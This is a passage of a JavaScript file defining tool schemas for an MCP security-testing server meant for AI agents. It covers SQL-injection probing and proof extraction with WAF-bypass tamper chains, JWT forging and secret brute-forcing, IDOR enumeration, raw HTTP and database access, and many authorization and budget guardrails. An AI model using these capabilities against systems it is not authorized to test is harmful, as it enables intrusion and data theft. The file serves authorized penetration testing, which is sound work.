import { serviceChangeTools, runServiceChangeTool } from './service-change-tools.mjs';
import { businessStateTools, businessStateModel, validateBusinessTransition } from './business-state-tools.mjs';
import { authBoundaryTools, auditAuthFlowPolicy, validateAuthBoundary } from './auth-boundary-tools.mjs';
/**
 * API Testing Plus MCP Server
 * Incremental tools: HTTP, Fuzz, Database, GraphQL, Audit
 */

import { Server } from '@modelcontextprotocol/sdk/server/index.js';
import { StdioServerTransport } from '@modelcontextprotocol/sdk/server/stdio.js';
import { ListToolsRequestSchema, CallToolRequestSchema } from '@modelcontextprotocol/sdk/types.js';
import { fileURLToPath } from 'url';
import { dirname, join } from 'path';
import { responseByteLimit, requestBoundedResponse, safeHttpError } from './bounded-http-response.mjs';
import { parserRegressionTools, auditParserControls, validateParserRegression } from './parser-regression-tools.mjs';
import { normalizeLegacyToolResultMetadata } from './legacy-tool-metadata.mjs';
import { interpretWorkflowResult } from './workflow-result.mjs';
import { WorkflowKernelManager } from './workflow-runner.mjs';
import { serializeToolResult } from './tool-output.mjs';
import { clientRegressionTools, validateClientRegression } from './client-regression-tools.mjs';

const __filename = fileURLToPath(import.meta.url);
const __dirname = dirname(__filename);

const PROBE_REQUEST_EXECUTION_SCHEMA = {
  type: 'object', description: 'Caller-reviewed business behavior. query requires basis; controlled-write additionally requires owned testObject, recovery plan and budget. No automatic rollback.',
  properties: {
    effect: { type: 'string', enum: ['query', 'controlled-write', 'unknown'] },
    basis: { type: 'string', description: 'Evidence that repeated requests only query, or can repeat on the stated test object.' },
    testObject: { type: 'string', description: 'Owned or explicitly authorized isolated test object, identity and boundary.' },
    recovery: { type: 'string', description: 'Specific restoration/cleanup or disposable-object plan; caller must execute and verify it.' },
    maxRequests: { type: 'integer', minimum: 1, description: 'Total per-request HTTP attempt budget, including baselines, probes and confirmations; automatic redirects are disabled.' }
  }, required: ['effect', 'basis']
};

// ============================================================================
// TOOL DEFINITIONS
// ============================================================================

const tools = [
  // === RCE execution-surface inventory (analysis only; never sends requests) ===
  {
    name: 'executionSurfaceInventory',
    description: 'Find keyword-only hints for possible execution surfaces in supplied requests, JS/HTML/error text and component names. Matching many words is not semantic confidence or tested coverage. Analysis-only: never sends network requests, evaluates code or returns raw source text. Covers command/argument, template/expression, deserialization, file conversion/archive, connectors, workflow/CI, admin/debug, cloud/container, agent, SSRF-to-management and async second-order signals.',
    inputSchema: {
      type: 'object',
      properties: {
        requests: { type: 'array', items: { type: 'object' }, description: 'Captured request summaries: {method,url,headers?,body?,contentType?}; bodies are classified locally.' },
        artifacts: { type: 'array', items: { type: 'object' }, description: 'Local text hints: {kind:"js|html|error|source|config",text,label?}; raw text is not returned.' },
        components: { type: 'array', items: { type: 'string' }, description: 'Observed component/product/version hints.' },
        maxEvidencePerSurface: { type: 'number', default: 8 }
      }
    }
  },
  // === Safe RCE probe planner (plan only; never sends requests or executes code) ===
  {
    name: 'safeExecProbePlan',
    description: 'Return a non-executing evidence plan for one known execution surface. The selected channel has an observation contract distinguishing evaluation, network access and actual code execution from a security boundary violation. Context keywords are review hints, not authorization or validation. The caller must adapt syntax, requests, scope and budget, execute authorized checks through existing tools, and verify real results; returning a plan does not mark a surface tested.',
    inputSchema: {
      type: 'object',
      properties: {
        surface: { type: 'string', description: 'Canonical surface from executionSurfaceInventory, e.g. template-expression, data-connector, archive-package-install, workflow-scheduler-ci, agent-remote-execution, ssrf-management-chain. Short aliases template, connector, archive, workflow, agent and legacy ssrf-management are accepted.' },
        context: { type: 'string', description: 'Optional context: stack, trigger, auth state, async behavior, or observed error (do not include secrets).' },
        channel: { type: 'string', enum: ['auto', 'reflection', 'oast', 'timing', 'version'], default: 'auto' }
      },
      required: ['surface']
    }
  },
  // === SQLi 自动探测（内置只读 payload 库 + 全输入位展平 + 按库判据）===
  {
    name: 'sqliAutoProbe',
    description: 'Collect SQL-injection signals from captured requests using built-in non-writing SQL payloads. Probe query, nested JSON, form, headers, optional cookies and numeric path positions. CANDIDATE/SIGNAL outputs require independent query-semantic and impact verification; errors, lengths and timing do not prove injection. SQL payload behavior does not establish HTTP business safety: non-GET/HEAD/OPTIONS requests default to deferred. Set each request.execution to query with a concrete basis for query POSTs, or controlled-write with basis, owned testObject, recovery plan and maxRequests budget. The tool never performs recovery. Attempts, usable baselines and completed positions are reported separately; original baseline and returned response evidence are retained.',
    inputSchema: {
      type: 'object',
      properties: {
        requests: { type: 'array', description: 'Real requests; business safety is reviewed per request, including HTTP operations that repeat side effects.', items: { type: 'object', properties: {
          method: { type: 'string', default: 'GET' }, url: { type: 'string' }, headers: { type: 'object' }, body: { type: 'string' }, contentType: { type: 'string' },
          execution: PROBE_REQUEST_EXECUTION_SCHEMA
        }, required: ['url'] } },
        fromTraffic: { type: 'object', description: 'Alternative to requests[]: pull captured packets from the traffic store. {host?,search?,contains?,method?,limit?,apiBase?,authHeader?}' },
        dbHint: { type: 'string', enum: ['auto', 'mysql', 'mssql', 'oracle', 'postgres', 'sqlite'], default: 'auto', description: 'Tunes time-based payload + error interpretation' },
        includeHeaders: { type: 'boolean', default: true, description: 'Probe common injectable headers (X-Forwarded-For/Referer/User-Agent/...)' },
        includeCookies: { type: 'boolean', default: false, description: 'Replace each cookie value with a probe derived from its original value; baseline keeps all original cookie values (off by default: may break session)' },
        includePathNumeric: { type: 'boolean', default: true, description: 'Probe numeric path segments (/api/user/123)' },
        exemptNames: { type: 'array', items: { type: 'string' }, description: 'Extra position names to skip (added to sign/nonce/ts/token/captcha/csrf)' },
        maxPositionsPerRequest: { type: 'number', default: 30 },
        timeBlindMs: { type: 'number', default: 3000, description: 'Delay payload duration in ms' },
        timeConfirm: { type: 'boolean', default: true, description: 'Re-run delay payload once to confirm a time-based hit' },
        rateLimit: { type: 'number', description: 'req/s throttle (applied OUTSIDE timing so it never pollutes time-based measurement)' },
        timeout: { type: 'number', default: 15000 },
        allowInsecure: { type: 'boolean', default: true },
        proxy: { type: 'object', description: '{host,port,protocol} to route via mitmproxy/Burp' },
        allowDestructive: { type: 'boolean', default: false, description: 'Deprecated compatibility field; does not authorize business writes or bypass request.execution requirements.' },
        skipWriteMethods: { type: 'boolean', default: false, description: 'Skip ALL non-GET/HEAD/OPTIONS requests' }
      },
      required: []
    }
  },
  // === SQLi 受控最小取证（确认注入后：证库名+规模，不脱库）===
  {
    name: 'sqliProvePoc',
    description: 'Structured minimal PoC extractor for an independently confirmed SQLi point. Supports fingerprint, table/row/column counts and limited schema metadata; sample-proof is opt-in, capped to 1 row x 4 columns and masked. Generated SQL has no writing statements, but HTTP requests can repeat business writes: request.execution follows the same contract as sqliAutoProbe. Query POST requires basis; controlled-write additionally requires isolated testObject, recovery and maxRequests. Attempts include baselines/calibration/extraction; redirects are not followed. This tool does not perform recovery, and response/timing channels require independent query and business verification.',
    inputSchema: {
      type: 'object',
      properties: {
        request: { type: 'object', description: 'Independently confirmed SQLi request with marker at the injection position; unknown business writes are deferred.', properties: {
          method: { type: 'string', default: 'GET' }, url: { type: 'string' }, headers: { type: 'object' }, body: { type: 'string' }, contentType: { type: 'string' }, execution: PROBE_REQUEST_EXECUTION_SCHEMA
        }, required: ['url'] },
        marker: { type: 'string', default: 'x9INJx9', description: 'Marker in request replaced by generated payload (place where the injectable value goes)' },
        origValue: { type: 'string', description: 'Original value at the injection position (spliced into the closure), e.g. alice or 1' },
        context: { type: 'string', enum: ['string', 'numeric'], default: 'string', description: 'SQL clause context (string=quoted, numeric=no quote)' },
        dbHint: { type: 'string', enum: ['mysql', 'postgres', 'mssql', 'oracle', 'sqlite'], default: 'mysql' },
        technique: { type: 'string', enum: ['auto', 'error', 'union', 'boolean', 'time'], default: 'auto' },
        intents: { type: 'array', items: { type: 'string' }, description: 'fingerprint|count-tables|count-rows|count-columns|list-tables|list-columns|sample-proof', default: ['fingerprint', 'count-tables'] },
        targetTable: { type: 'string', description: 'Table for count-rows/count-columns/list-columns/sample-proof' },
        targetSchema: { type: 'string', description: 'Schema/db (default: current database)' },
        maxCountBits: { type: 'number', default: 40, description: 'Blind bisection upper bound 2^bits for counts' },
        maxStrLen: { type: 'number', default: 64, description: 'Max chars per blind string extraction' },
        listLimit: { type: 'number', default: 10, description: 'Max items for list-tables/list-columns' },
        allowSampleProof: { type: 'boolean', default: false, description: 'RED LINE gate: allow reading real row values (auto-masked). Default OFF.' },
        maxRows: { type: 'number', default: 1 },
        maxCols: { type: 'number', default: 4 },
        requestBudget: { type: 'integer', minimum: 1, default: 3000, description: 'Total HTTP attempts including baseline/calibration/extraction; bounded further by request.execution.maxRequests. Redirects are not followed.' },
        rateLimit: { type: 'number' },
        timeout: { type: 'number', default: 15000 },
        allowInsecure: { type: 'boolean', default: true },
        proxy: { type: 'object' },
        wafBypass: { type: 'boolean', default: true, description: 'WAF 绕过总开关。true(默认)=被拦时自动挑一套只读 tamper 绕过并锁定;false=只裸打。绕过决策也可由 AI 主导:读返回里的 waf.attempts(每套尝试的 blocked/status/拦截特征 signature),据此用 tampers 传自定义链,或在调用层换注入位置(query↔json↔header↔path)/换 Content-Type/再套一层编码后重调。' },
        tampers: { type: 'array', items: { type: 'string' }, description: 'AI 自定义 tamper 链(给了就完全接管,只用这套,不跑内置候选)。可用只读原语(全部保持读语义,不越只读红线):randomcase(关键字大小写混淆) space2comment(空格→/**/) versioned(MySQL /*!50000*/版本内联) equal2like(=→LIKE) gt2between(x>N→NOT BETWEEN 0 AND N,绕 > 拦截)。按目标 WAF 现场组合,如 ["gt2between","randomcase","space2comment"]。' }
      },
      required: ['request', 'origValue']
    }
  },
  // HTTP Tools
  {
    name: 'sendConcurrentRequests',
    description: 'Send concurrent HTTP requests with rate control',
    inputSchema: {
      type: 'object',
      properties: {
        requests: {
          type: 'array',
          items: {
            type: 'object',
            properties: {
              method: { type: 'string' },
              url: { type: 'string' },
              headers: { type: 'object' },
              body: { type: 'string' }
            }
          }
        },
        concurrency: { type: 'number', default: 5 },
        rateLimit: { type: 'number', description: 'Requests per second' }
      }
    }
  },
  // Fuzzing
  {
    name: 'fuzzApiEndpoints',
    description: 'Compare caller-supplied payloads against the unchanged original request, mutating one selected input at a time and preserving its session and other fields. Missing/denied baselines, partial responses and unexecuted probes never count as completed coverage. Signals require manual business validation and do not confirm vulnerabilities. Business-changing requests require execution review and a bounded controlled-write plan. For SSRF, the caller must actively verify the current SRC official website for a dedicated complete SSRF URL and its usage requirements before choosing payloads; follow rules/ssrf-proof-target.md. Record found, confirmed_absent or unresolved: found uses the verified official URL first; evidence-backed confirmed_absent permits a self-controlled target in the normal lookup path. A documented unreachable exception with recorded connection failures and control/authorization evidence may select primary_pending_official; it never verifies official requirements or a vulnerability. Inaccessible official pages, missing login or an unchecked website are unresolved, with no localhost/127.0.0.1 or cloud-metadata fallback. This tool does not check the website or choose default payloads. For resource SSRF inputs, recover the consumer resource contract (suffix, response MIME, valid bytes/decoding and trigger) for the actual image, presentation, document or media business. Follow rules/ssrf-resource-scenarios.md: distinguish direct URLs from supported internal file references or manifests, preserve the exact official destination, and do not append .png/.ppt/.mp4 to fixed official paths. Trace preview/conversion/view/download consumers, server/worker attribution, jobs and output artifacts; retain observed HTTP requests even if rendering fails. A URL string, hyperlink, MP4 metadata or client-only request does not establish server SSRF.',
    inputSchema: {
      type: 'object',
      properties: {
        baseUrl: { type: 'string', description: 'Base URL for endpoint paths; full endpoint/request URLs are also accepted.' },
        headers: { type: 'object', description: 'Original headers shared by endpoints; endpoint/request headers override matching names case-insensitively.' },
        endpoints: {
          type: 'array',
          description: 'Supply the original request via request:{url,method,headers,body,contentType,query}, or equivalent endpoint fields. params[] selects query inputs; {name,value} can provide an explicit original value if absent from the URL. No fabricated baseline is sent.',
          items: {
            type: 'object',
            properties: {
              path: { type: 'string' },
              url: { type: 'string' },
              method: { type: 'string' },
              headers: { type: 'object' },
              body: { description: 'Original body text or JSON value; original text is preferred for exact replay.' },
              contentType: { type: 'string' },
              query: { type: 'object', description: 'Original query values; scalar values or arrays. A complete captured URL is preferred.' },
              request: { type: 'object', description: 'Original sendHttpRequest fields. params/query here are original query values, unlike endpoint.params selectors.', additionalProperties: true },
              params: { type: 'array', items: {}, description: 'Query selectors: names or {name,value?,occurrence?}; duplicate occurrences are tested separately, zero-based.' },
              headerName: { type: 'string', description: 'Single header to mutate; default X-Fuzz. Original headers remain in the baseline.' },
              bodyField: { type: 'string', description: 'Literal JSON key or form-field name. Without a selector, existing body leaves are tested separately.' },
              bodyPath: { type: 'array', items: { type: ['string', 'integer'] }, description: 'Exact JSON path segments; dots/brackets in a key remain literal.' },
              pathSegment: { type: 'integer', minimum: 0, description: 'Index in pathname.split("/") to replace; omitted retains legacy appended-path probing. Changed paths require applicable pathReview evidence, even when the original route is declared query.' },
              pathReview: {
                type: 'object', description: 'Scope of execution evidence for changed paths. Original query basis is not inherited by a new route. Known object-ID segments can remain in the same reviewed operation; other paths need a specific variant execution review.',
                properties: {
                  objectId: {
                    type: 'object', description: 'Use only when actual route evidence establishes that this segment is an object identifier within the same operation, not a function/action selector. Requires explicit original query or controlled-write execution and an unchanged normalized route skeleton. Dot segments and encoded path separators need a precise variants review.',
                    properties: { segment: { type: 'integer', minimum: 0 }, basis: { type: 'string', minLength: 1 } }, required: ['segment', 'basis']
                  },
                  variants: {
                    type: 'array', items: {
                      type: 'object', description: 'Review a precise resulting pathname separately. The execution budget includes the original baseline and is capped by any original endpoint budget.',
                      properties: {
                        pathname: { type: 'string', description: 'Exact new URL pathname, including encoded segments, on the original origin.' },
                        execution: {
                          type: 'object', properties: {
                            effect: { type: 'string', enum: ['query', 'controlled-write', 'unknown'] }, basis: { type: 'string' },
                            testObject: { type: 'string' }, recovery: { type: 'string' }, maxRequests: { type: 'integer', minimum: 1 }
                          }, required: ['effect', 'basis']
                        }
                      }, required: ['pathname', 'execution']
                    }
                  }
                }
              },
              baselineValue: { type: 'string', description: 'Explicit original query/form/JSON value for a legacy selector absent from the original request; never guessed.' },
              baselineExpectation: {
                type: 'object', description: 'Optional observed normal-business assertion. With none, the result describes response comparison only, not verified functional coverage.',
                properties: { jsonPath: { type: 'array', items: { type: ['string', 'integer'] } }, equals: {}, textIncludes: { type: 'string', minLength: 1 } }, additionalProperties: false
              },
              execution: {
                type: 'object', description: 'Caller-reviewed framework business-effect contract: query requires basis; controlled-write additionally requires owned testObject, recovery and maxRequests. Caller performs and verifies recovery.',
                properties: {
                  effect: { type: 'string', enum: ['query', 'controlled-write', 'unknown'] },
                  basis: { type: 'string' }, testObject: { type: 'string' }, recovery: { type: 'string' },
                  maxRequests: { type: 'integer', minimum: 1, description: 'Total HTTP attempt budget for this endpoint, including baselines. Redirects are disabled.' }
                }, required: ['effect', 'basis']
              }
            }
          }
        },
        fuzzType: { type: 'string', enum: ['params', 'headers', 'body', 'path'], default: 'params' },
        payloads: { type: 'array', items: { type: 'string' }, description: 'Required exact payloads supplied by the caller; no built-in payload library. SSRF requires an active check of the current SRC official website for its complete dedicated URL and usage requirements (rules/ssrf-proof-target.md): found means official URL first; evidence-backed confirmed_absent permits a self-controlled target; unresolved includes inaccessible pages, missing login or no check and never falls back to localhost/127.0.0.1 or cloud metadata. For a genuinely network-unreachable known official facility, the documented unreachable exception may use a recorded authorized observer as primary_pending_official, with no automatic SSRF verdict. Resource probes must match the real business suffix, response MIME, valid bytes/decoding and trigger. For supported internal file references, keep the carrier acquisition URL separate from the recorded internal destination (rules/ssrf-resource-scenarios.md); do not append .png/.ppt/.mp4 to a fixed official target. Verify actual parser support and preview/conversion/view/download stages, server/worker attribution and artifact mapping; preserve HTTP observations separately from rendering errors.' },
        rateLimit: { type: 'number', default: 100 },
        timeout: { type: 'integer', minimum: 1, default: 10000 },
        maxBytes: { type: 'integer', minimum: 1, description: 'Maximum response preview bytes; incomplete responses cannot complete a comparison.' },
        allowInsecure: { type: 'boolean', default: false },
        proxy: { type: 'object', description: 'Optional {host,port,protocol} to route via mitmproxy/Burp' }
      },
      required: ['endpoints', 'payloads']
    }
  },
  // Database - PostgreSQL
  {
    name: 'queryPostgres',
    description: 'Execute PostgreSQL query',
    inputSchema: {
      type: 'object',
      properties: {
        host: { type: 'string' },
        port: { type: 'number', default: 5432 },
        database: { type: 'string' },
        username: { type: 'string' },
        password: { type: 'string' },
        query: { type: 'string' },
        timeout: { type: 'number', default: 10000 }
      },
      required: ['host', 'database', 'query']
    }
  },
  {
    name: 'listPostgresTables',
    description: 'List PostgreSQL tables',
    inputSchema: {
      type: 'object',
      properties: {
        host: { type: 'string' },
        port: { type: 'number', default: 5432 },
        database: { type: 'string' },
        username: { type: 'string' },
        password: { type: 'string' },
        schema: { type: 'string', default: 'public' }
      },
      required: ['host', 'database']
    }
  },
  // Database - Redis
  {
    name: 'redisCommand',
    description: 'Execute Redis command',
    inputSchema: {
      type: 'object',
      properties: {
        host: { type: 'string', default: '127.0.0.1' },
        port: { type: 'number', default: 6379 },
        username: { type: 'string', description: 'Redis 6+ ACL user (optional)' },
        password: { type: 'string' },
        db: { type: 'number', default: 0 },
        command: { type: 'array', items: { type: 'string' } }
      },
      required: ['command']
    }
  },
  {
    name: 'redisKeys',
    description: 'List Redis keys with pattern',
    inputSchema: {
      type: 'object',
      properties: {
        host: { type: 'string', default: '127.0.0.1' },
        port: { type: 'number', default: 6379 },
        username: { type: 'string', description: 'Redis 6+ ACL user (optional)' },
        password: { type: 'string' },
        db: { type: 'number', default: 0 },
        pattern: { type: 'string', default: '*' },
        count: { type: 'number', default: 100 }
      }
    }
  },
  {
    name: 'redisGet',
    description: 'Get Redis value by key',
    inputSchema: {
      type: 'object',
      properties: {
        host: { type: 'string', default: '127.0.0.1' },
        port: { type: 'number', default: 6379 },
        username: { type: 'string', description: 'Redis 6+ ACL user (optional)' },
        password: { type: 'string' },
        db: { type: 'number', default: 0 },
        key: { type: 'string' }
      },
      required: ['key']
    }
  },
  // Database - MySQL / MariaDB
  {
    name: 'queryMySQL',
    description: 'Execute MySQL/MariaDB query',
    inputSchema: {
      type: 'object',
      properties: {
        host: { type: 'string', default: '127.0.0.1' },
        port: { type: 'number', default: 3306 },
        database: { type: 'string' },
        username: { type: 'string' },
        password: { type: 'string' },
        query: { type: 'string' },
        timeout: { type: 'number', default: 10000 }
      },
      required: ['host', 'query']
    }
  },
  {
    name: 'listMySQLTables',
    description: 'List MySQL/MariaDB tables in a database',
    inputSchema: {
      type: 'object',
      properties: {
        host: { type: 'string', default: '127.0.0.1' },
        port: { type: 'number', default: 3306 },
        database: { type: 'string' },
        username: { type: 'string' },
        password: { type: 'string' }
      },
      required: ['host', 'database']
    }
  },
  // Database - SQL Server (MSSQL)
  {
    name: 'queryMSSQL',
    description: 'Execute SQL Server (MSSQL) query',
    inputSchema: {
      type: 'object',
      properties: {
        host: { type: 'string', default: '127.0.0.1' },
        port: { type: 'number', default: 1433 },
        database: { type: 'string' },
        username: { type: 'string' },
        password: { type: 'string' },
        query: { type: 'string' },
        encrypt: { type: 'boolean', default: true, description: 'TLS encrypt (Azure requires true)' },
        trustServerCertificate: { type: 'boolean', default: true },
        timeout: { type: 'number', default: 15000 }
      },
      required: ['host', 'query']
    }
  },
  {
    name: 'listMSSQLTables',
    description: 'List SQL Server (MSSQL) tables',
    inputSchema: {
      type: 'object',
      properties: {
        host: { type: 'string', default: '127.0.0.1' },
        port: { type: 'number', default: 1433 },
        database: { type: 'string' },
        username: { type: 'string' },
        password: { type: 'string' },
        encrypt: { type: 'boolean', default: true },
        trustServerCertificate: { type: 'boolean', default: true }
      },
      required: ['host', 'database']
    }
  },
  // Database - MongoDB
  {
    name: 'mongoFind',
    description: 'Query a MongoDB collection (find with optional filter/limit)',
    inputSchema: {
      type: 'object',
      properties: {
        uri: { type: 'string', description: 'mongodb:// connection string; overrides host/port/auth if set' },
        host: { type: 'string', default: '127.0.0.1' },
        port: { type: 'number', default: 27017 },
        username: { type: 'string' },
        password: { type: 'string' },
        database: { type: 'string' },
        collection: { type: 'string' },
        filter: { type: 'object', default: {} },
        limit: { type: 'number', default: 50 },
        timeout: { type: 'number', default: 10000 }
      },
      required: ['database', 'collection']
    }
  },
  {
    name: 'listMongoCollections',
    description: 'List collections in a MongoDB database',
    inputSchema: {
      type: 'object',
      properties: {
        uri: { type: 'string' },
        host: { type: 'string', default: '127.0.0.1' },
        port: { type: 'number', default: 27017 },
        username: { type: 'string' },
        password: { type: 'string' },
        database: { type: 'string' },
        timeout: { type: 'number', default: 10000 }
      },
      required: ['database']
    }
  },
  // Database - SQLite (Node built-in node:sqlite)
  {
    name: 'querySQLite',
    description: 'Execute a query against a local SQLite .db file (uses Node built-in node:sqlite)',
    inputSchema: {
      type: 'object',
      properties: {
        file: { type: 'string', description: 'Path to the SQLite database file' },
        query: { type: 'string' },
        params: { type: 'array', items: {}, default: [] },
        readonly: { type: 'boolean', default: false }
      },
      required: ['file', 'query']
    }
  },
  {
    name: 'listSQLiteTables',
    description: 'List tables/views in a local SQLite .db file',
    inputSchema: {
      type: 'object',
      properties: {
        file: { type: 'string' }
      },
      required: ['file']
    }
  },
  ...parserRegressionTools,
  // JWT toolkit
  {
    name: 'jwtDecode',
    description: 'Decode a JWT (header + payload) without verifying the signature',
    inputSchema: {
      type: 'object',
      properties: { token: { type: 'string' } },
      required: ['token']
    }
  },
  {
    name: 'jwtSign',
    description: 'Create/sign a JWT. Supports HS256/384/512 (secret) and RS/PS256/384/512 (privateKey). algorithm:"none" produces an unsigned token.',
    inputSchema: {
      type: 'object',
      properties: {
        payload: { type: 'object' },
        header: { type: 'object', description: 'Extra header fields (merged)' },
        algorithm: { type: 'string', default: 'HS256' },
        secret: { type: 'string', description: 'HMAC secret for HS*' },
        privateKey: { type: 'string', description: 'PEM private key for RS*/PS*' }
      },
      required: ['payload']
    }
  },
  {
    name: 'jwtTamper',
    description: 'Attack a JWT: modify claims/header, force alg:none, inject kid, and (re)sign with a candidate secret',
    inputSchema: {
      type: 'object',
      properties: {
        token: { type: 'string' },
        setClaims: { type: 'object', description: 'Payload claims to add/override' },
        setHeader: { type: 'object', description: 'Header fields to add/override' },
        alg: { type: 'string', description: 'Target algorithm; use "none" for the alg-none attack' },
        kid: { type: 'string', description: 'Inject a kid header value' },
        secret: { type: 'string', description: 'Secret to re-sign with (HS*)' }
      },
      required: ['token']
    }
  },
  {
    name: 'jwtBrute',
    description: 'Brute-force an HS256/384/512 JWT signing secret from a wordlist',
    inputSchema: {
      type: 'object',
      properties: {
        token: { type: 'string' },
        wordlist: { type: 'array', items: { type: 'string' }, description: 'Candidate secrets' },
        wordlistFile: { type: 'string', description: 'Path to a newline-delimited wordlist file' },
        algorithms: { type: 'array', items: { type: 'string' }, description: 'Algorithms to try (default: from token header)' }
      },
      required: ['token']
    }
  },
  // Authorization testing (IDOR / BOLA / BFLA)
  {
    name: 'authMatrixTest',
    description: 'Compare a captured request under up to 100 explicitly supplied identities. Shared credential headers are removed before adding each identity, with case-insensitive overrides. Query/body credentials remain caller-reviewed; an identity label does not verify authentication. Non-query HTTP methods require execution review; controlled writes require owned testObject, recovery and maxRequests. Redirects default off. Fingerprints, 2xx and business signals never confirm broken authorization.',
    inputSchema: {
      type: 'object',
      properties: {
        method: { type: 'string', default: 'GET' },
        url: { type: 'string' },
        headers: { type: 'object' },
        body: { type: 'string' },
        contentType: { type: 'string' },
        execution: PROBE_REQUEST_EXECUTION_SCHEMA,
        credentialHeaders: { type: 'array', items: { type: 'string' }, description: 'Additional shared identity header names to remove, case-insensitively. Each identity must supply its own credentials in identities[].headers/token.' },
        identities: {
          type: 'array',
          description: 'Each: {name, token?, tokenHeader?=Authorization, tokenPrefix?="Bearer ", headers?}',
          items: { type: 'object' }
        },
        followRedirects: { type: 'boolean', default: false, description: 'Off by default to retain the original authorization response; forced off for controlled writes or a finite execution.maxRequests budget.' },
        allowInsecure: { type: 'boolean', default: false },
        proxy: { type: 'object' }
      },
      required: ['url', 'identities']
    }
  },
  {
    name: 'idorProbe',
    description: 'Compare explicitly authorized object identifiers through a bounded values/range set. URL replacements are encoded raw values and cannot change the template origin. Range integers, step direction and total size are checked before any request. Non-query methods require execution review; controlled writes require owned testObject, recovery and maxRequests. Redirects default off. Responses, 2xx, hashes and reflected IDs do not confirm IDOR; verify identity, ownership, policy and actual effects.',
    inputSchema: {
      type: 'object',
      properties: {
        method: { type: 'string', default: 'GET' },
        urlTemplate: { type: 'string', description: 'URL with placeholder, e.g. https://x/api/user/FUZZ' },
        bodyTemplate: { type: 'string', description: 'Body with placeholder (optional)' },
        placeholder: { type: 'string', default: 'FUZZ' },
        values: { type: 'array', items: {}, description: 'Raw string/finite-number identifiers for known authorized test objects; URL substitution encodes each value.' },
        range: { type: 'object', description: '{start,end,step?}: safe integers, positive step ascending or negative descending; not authorization to enumerate unknown users.' },
        maxValues: { type: 'integer', minimum: 1, maximum: 1000, default: 100 },
        headers: { type: 'object' },
        contentType: { type: 'string' },
        execution: PROBE_REQUEST_EXECUTION_SCHEMA,
        token: { type: 'string' },
        tokenHeader: { type: 'string', default: 'Authorization' },
        tokenPrefix: { type: 'string', default: 'Bearer ' },
        followRedirects: { type: 'boolean', default: false, description: 'Forced off for controlled writes or finite execution.maxRequests budgets.' },
        allowInsecure: { type: 'boolean', default: false },
        proxy: { type: 'object' }
      },
      required: ['urlTemplate']
    }
  },
  // Raw HTTP (Burp Repeater style)
  {
    name: 'httpRaw',
    description: 'Send a fully-controlled HTTP request. Structured mode (method/url/headers/body) routes via axios (proxy/redirect support). Raw mode (paste a raw HTTP request in "raw" + host/port/tls) sends bytes over a socket for Repeater-level fidelity and returns the raw response.',
    inputSchema: {
      type: 'object',
      properties: {
        raw: { type: 'string', description: 'Raw HTTP request text (request line + headers + blank line + body). Triggers socket mode.' },
        host: { type: 'string', description: 'Target host (raw mode)' },
        port: { type: 'number', description: 'Target port (raw mode; default 443 if tls else 80)' },
        tls: { type: 'boolean', description: 'Use TLS (raw mode)' },
        servername: { type: 'string', description: 'TLS SNI override (raw mode)' },
        normalizeNewlines: { type: 'boolean', default: true, description: 'Convert LF to CRLF in raw mode' },
        method: { type: 'string', description: 'Structured mode HTTP method' },
        url: { type: 'string', description: 'Structured mode full URL' },
        headers: { type: 'object' },
        body: { type: 'string' },
        contentType: { type: 'string' },
        followRedirects: { type: 'boolean', default: false },
        maxRedirects: { type: 'number', default: 0 },
        allowInsecure: { type: 'boolean', default: true },
        proxy: { type: 'object', description: 'Structured mode proxy {host,port,protocol}' },
        timeout: { type: 'number', default: 15000 },
        maxBytes: { type: 'number', default: 524288, description: 'Structured mode: bound decompressed reception and the body preview to N UTF-8 bytes (default 512KB, max 2MB). Oversized responses are canceled and marked truncated/incomplete; this is not a security conclusion. Central 8MB frame cap also applies.' }
      }
    }
  },
  // Elasticsearch / OpenSearch (HTTP/JSON)
  {
    name: 'esSearch',
    description: 'Run a search against Elasticsearch/OpenSearch (_search on an index)',
    inputSchema: {
      type: 'object',
      properties: {
        baseUrl: { type: 'string', description: 'e.g. http://host:9200' },
        index: { type: 'string', default: '_all' },
        query: { type: 'object', description: 'ES query DSL (default: match_all)' },
        size: { type: 'number', default: 10 },
        username: { type: 'string' },
        password: { type: 'string' },
        apiKey: { type: 'string', description: 'Base64 ApiKey (Authorization: ApiKey ...)' },
        insecure: { type: 'boolean', default: true },
        timeout: { type: 'number', default: 15000 }
      },
      required: ['baseUrl']
    }
  },
  {
    name: 'esIndices',
    description: 'List Elasticsearch/OpenSearch indices (_cat/indices)',
    inputSchema: {
      type: 'object',
      properties: {
        baseUrl: { type: 'string' },
        username: { type: 'string' },
        password: { type: 'string' },
        apiKey: { type: 'string' },
        insecure: { type: 'boolean', default: true },
        timeout: { type: 'number', default: 15000 }
      },
      required: ['baseUrl']
    }
  },
  {
    name: 'esRequest',
    description: 'Generic Elasticsearch/OpenSearch REST call (any method/path/body)',
    inputSchema: {
      type: 'object',
      properties: {
        baseUrl: { type: 'string' },
        method: { type: 'string', default: 'GET' },
        path: { type: 'string', description: 'e.g. /_cluster/health' },
        body: { type: 'object' },
        username: { type: 'string' },
        password: { type: 'string' },
        apiKey: { type: 'string' },
        insecure: { type: 'boolean', default: true },
        timeout: { type: 'number', default: 15000 }
      },
      required: ['baseUrl', 'path']
    }
  },
  // gRPC (server reflection, grpcurl-style)
  {
    name: 'grpcList',
    description: 'List gRPC services and methods via server reflection (like grpcurl -plaintext host:port list)',
    inputSchema: {
      type: 'object',
      properties: {
        address: { type: 'string', description: 'host:port' },
        plaintext: { type: 'boolean', default: true },
        timeout: { type: 'number', default: 10000 }
      },
      required: ['address']
    }
  },
  {
    name: 'grpcCall',
    description: 'Call a unary gRPC method resolved via server reflection (like grpcurl -d ...)',
    inputSchema: {
      type: 'object',
      properties: {
        address: { type: 'string', description: 'host:port' },
        service: { type: 'string', description: 'Fully-qualified service, e.g. pkg.Service' },
        method: { type: 'string' },
        data: { type: 'object', description: 'Request message as JSON' },
        metadata: { type: 'object', description: 'gRPC metadata key/value' },
        plaintext: { type: 'boolean', default: true },
        timeout: { type: 'number', default: 15000 }
      },
      required: ['address', 'service', 'method']
    }
  },
  // Message queues
  {
    name: 'kafkaListTopics',
    description: 'List Kafka topics',
    inputSchema: {
      type: 'object',
      properties: {
        brokers: { type: 'array', items: { type: 'string' }, description: 'e.g. ["host:9092"]' },
        ssl: { type: 'boolean', default: false },
        sasl: { type: 'object', description: '{mechanism, username, password}' },
        timeout: { type: 'number', default: 10000 }
      },
      required: ['brokers']
    }
  },
  {
    name: 'kafkaProduce',
    description: 'Produce message(s) to a Kafka topic',
    inputSchema: {
      type: 'object',
      properties: {
        brokers: { type: 'array', items: { type: 'string' } },
        topic: { type: 'string' },
        messages: { type: 'array', items: { type: 'object' }, description: 'Each {key?, value}' },
